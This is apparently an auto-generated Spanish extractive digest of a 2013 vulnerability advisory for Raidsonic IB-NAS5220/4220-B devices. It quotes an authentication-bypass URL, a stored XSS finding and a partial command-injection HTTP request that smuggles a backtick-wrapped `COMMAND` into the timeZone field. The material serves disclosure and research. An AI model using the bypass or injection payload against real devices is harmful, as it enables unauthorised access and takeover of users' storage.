# docs/tesoro_federado/prompts/prompts_extraidos/24499.txt

- Unidades analizadas: 20
- Bytes: 2542 · SHA256: `7b967e8a80d74ce56d89f9c1843db8f9dbd2d4c27bbfb2fa234f9220a27ab890`
- Score maximo: 4.4000 · PROC=0 COND=0 MED=0 CAUSA=0

## 1. Sintesis extractiva

- (L6) Product Name IB-NAS5220 / IB-NAS4220-B Tested Firmware IB5220: 2.6.3-20100206S Tested Firmware IB4220: 2.6.3.IB.1.RS.1
- (L61) August 2012 - discovered vulnerability 27.08.2012 - contacted vendor with vulnerability details for IB-NAS4220-B 28.08.2012 - vendor responded that they will not publish an update 15.10.2012 - contacted vendor with vulnerability details for
- (L10) Firmware Download: http://www.raidsonic.de/data/Downloads/Firmware/IB-NAS5220_standard.zip
- (L25) Screenshot: http://www.s3cur1ty.de/sites/www.s3cur1ty.de/files/images/ICY-Box-Stored-XSS.png
- (L31) Example Exploit: POST /cgi/time/timeHandler.cgi HTTP/1.1 Host: 192.168.178.41 User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64; rv:16.0) Gecko/20100101 Firefox/16.0 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8 Accep

## 2. Nucleos rankeados

### 2.1 [L6] score 4.4000 · RARO,NUM

> Product Name IB-NAS5220 / IB-NAS4220-B Tested Firmware IB5220: 2.6.3-20100206S Tested Firmware IB4220: 2.6.3.IB.1.RS.1

### 2.2 [L61] score 4.1000 · RARO,NUM

> August 2012 - discovered vulnerability 27.08.2012 - contacted vendor with vulnerability details for IB-NAS4220-B 28.08.2012 - vendor responded that they will not publish an update 15.10.2012 - contacted vendor with vulnerability details for IB-NAS5220 15.10.2012 - vendor responded that they will not publish an update 12.02.2013 - public release ===================== Advisory end =====================

### 2.3 [L10] score 3.9000 · RARO,NUM

> Firmware Download: http://www.raidsonic.de/data/Downloads/Firmware/IB-NAS5220_standard.zip

### 2.4 [L25] score 3.9000 · RARO,NUM

> Screenshot: http://www.s3cur1ty.de/sites/www.s3cur1ty.de/files/images/ICY-Box-Stored-XSS.png

### 2.5 [L31] score 3.9000 · RARO,NUM

> Example Exploit: POST /cgi/time/timeHandler.cgi HTTP/1.1 Host: 192.168.178.41 User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64; rv:16.0) Gecko/20100101 Firefox/16.0 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8 Accept-Language: de-de,de;q=0.8,en-us;q=0.5,en;q=0.3 Accept-Encoding: gzip, deflate Proxy-Connection: keep-alive Referer: http://192.168.178.41/cgi/time/time.cgi Content-Type: application/x-www-form-urlencoded Content-Length: 186

### 2.6 [L43] score 3.9000 · RARO,NUM

> month=1&date=1&year=2007&hour=12&minute=10&m=PM&timeZone=Amsterdam`COMMAND`&ntp_type=default&ntpServer=none&old_date=+1+12007&old_time=1210&old_timeZone=Amsterdam&renew=0

### 2.7 [L45] score 3.9000 · RARO,NUM

> Screenshot: http://www.s3cur1ty.de/sites/www.s3cur1ty.de/files/images/Raidsonic-IB-NAS-command-execution.png

### 2.8 [L53] score 3.9000 · RARO,NUM

> The vulnerability was discovered by Michael Messner Mail: devnull#at#s3cur1ty#dot#de Web: http://www.s3cur1ty.de Advisory URL: http://www.s3cur1ty.de/m1adv2013-010 Twitter: @s3cur1ty_de

### 2.9 [L1] score 3.2000 · RARO,NUM

> Device Name: IB-NAS5220 / IB-NAS4220-B Vendor: Raidsonic

### 2.10 [L16] score 3.2000 · RARO

> -> Access the following URL to bypass the login procedure: http://<IP>/nav.cgi?foldName=adm&localePreference=en

### 2.11 [L23] score 3.2000 · RARO

> Injecting scripts into the parameter ntp_name reveals that this parameter is not properly validated for malicious input. You are able to place this script without authentication.

### 2.12 [L29] score 3.2000 · RARO

> The vulnerability is caused by missing input validation in the ping_size parameter and can be exploited to inject and execute arbitrary shell commands.

## 3. Puntos ciegos (alta rareza, baja senal superficial)

- (L16) score 3.2000 · RARO — -> Access the following URL to bypass the login procedure: http://<IP>/nav.cgi?foldName=adm&localePreference=en
- (L23) score 3.2000 · RARO — Injecting scripts into the parameter ntp_name reveals that this parameter is not properly validated for malicious input
- (L29) score 3.2000 · RARO — The vulnerability is caused by missing input validation in the ping_size parameter and can be exploited to inject and execute arbitrary shell commands.
- (L4) score 2.5000 · RARO — ============ Vulnerable Firmware Releases: ============
- (L27) score 1.4458 · RARO — * Unauthenticated OS Command Injection

## 4. Protocolo de replica

El material no contiene una secuencia procedimental suficiente (unidades PROC=0). No se sintetizan pasos ausentes.

### 4.1 Precondiciones

Sin condiciones explicitas en el texto.

### 4.2 Comprobaciones

Sin magnitudes ni criterios de verificacion declarados.

### 4.3 Por que ocurre

El texto no expone relaciones causales explicitas.

## 5. Vacios declarados

- Sin secuencia replicable completa.
- Sin mecanismo causal declarado.
- Sin criterios de medicion.
- Sin precondiciones.

